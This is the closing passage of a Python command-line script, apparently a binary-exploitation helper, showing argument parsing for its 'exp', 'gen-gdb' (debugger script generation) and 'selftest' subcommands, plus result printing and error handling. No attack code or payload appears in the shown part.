    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_exp)

    p = sub.add_parser("gen-gdb", help="生成 .gdb 断链验证脚本（pwndbg 缺失降级）")
    p.add_argument("--bin", required=True)
    p.add_argument("--offset", type=lambda s: int(s, 0), default=None)
    p.add_argument("--poc", default="poc.bin")
    p.add_argument("--arch", default="x86_64", choices=sorted(ARCH_BITS))
    p.add_argument("--brk", type=lambda s: int(s, 0), default=None)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_gdb)

    p = sub.add_parser("selftest", help="纯内存断言")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=None)

    ns = ap.parse_args(argv)
    if ns.cmd == "selftest":
        res = selftest()
        if ns.json:
            emit_json(res)
        else:
            for c in res["checks"]:
                print("%s %-40s %s" % ("ok  " if c["ok"] else "FAIL", c["name"], c["detail"]))
            print("failed=%d / total=%d" % (res["failed"], res["total"]))
        return 0 if res["failed"] == 0 else 1
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return exc.rc


if __name__ == "__main__":
    sys.exit(main())
